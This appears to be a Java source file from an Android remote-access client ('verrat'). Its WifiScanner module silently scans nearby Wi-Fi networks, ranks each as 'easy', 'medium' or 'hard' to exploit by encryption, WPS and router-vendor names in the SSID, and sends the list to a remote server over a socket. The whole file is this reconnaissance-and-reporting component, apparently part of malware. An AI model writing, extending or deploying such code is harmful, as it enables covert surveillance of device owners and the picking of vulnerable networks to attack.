package com.verrat.client.modules;

import android.content.Context;
import android.net.wifi.ScanResult;
import android.net.wifi.WifiManager;
import android.util.Log;
import com.verrat.client.utils.SocketClient;
import org.json.JSONArray;
import org.json.JSONObject;

import java.util.List;

public class WifiScanner {
    private static final String TAG = "WifiScanner";
    private final Context ctx;

    // Known vulnerable router fingerprints (CVE references)
    private static final String[] VULN_MODELS = {
        "TPLink", "D-Link", "Netgear", "Asus", "Linksys",
        "Belkin", "ZTE", "Huawei", "Mikrotik"
    };

    public WifiScanner(Context ctx) { this.ctx = ctx; }

    public void scan(SocketClient socket) {
        try {
            WifiManager wm = (WifiManager)
                ctx.getApplicationContext().getSystemService(Context.WIFI_SERVICE);
            if (wm == null || !wm.isWifiEnabled()) return;

            wm.startScan();
            List<ScanResult> results = wm.getScanResults();
            if (results == null || results.isEmpty()) return;

            JSONArray arr = new JSONArray();
            for (ScanResult r : results) {
                JSONObject obj = new JSONObject();
                obj.put("type",        "wifi");
                obj.put("name",        r.SSID);
                obj.put("address",     r.BSSID);
                obj.put("rssi",        r.level);
                obj.put("is_rooted",   false);
                obj.put("exploitable", assessWifi(r));
                arr.put(obj);
            }
            if (arr.length() > 0) {
                socket.emitData("nearby", arr);
            }
        } catch (Exception e) {
            Log.e(TAG, "scan: " + e.getMessage());
        }
    }

    /**
     * Assess exploitability:
     * - Open networks = easy
     * - WEP = easy
     * - WPS active + strong signal = medium
     * - WPA2/3 strong = hard
     */
    private String assessWifi(ScanResult r) {
        String cap = r.capabilities;
        if (cap == null || cap.isEmpty() || cap.equals("[ESS]")) return "easy";  // open
        if (cap.contains("WEP"))                                   return "easy";
        if (cap.contains("WPS") && r.level >= -70)                return "medium";
        if (cap.contains("WPA3"))                                  return "hard";
        // WPA2 with known vendor
        for (String v : VULN_MODELS) {
            if (r.SSID != null && r.SSID.toLowerCase().contains(v.toLowerCase()))
                return "medium";
        }
        return "hard";
    }
}
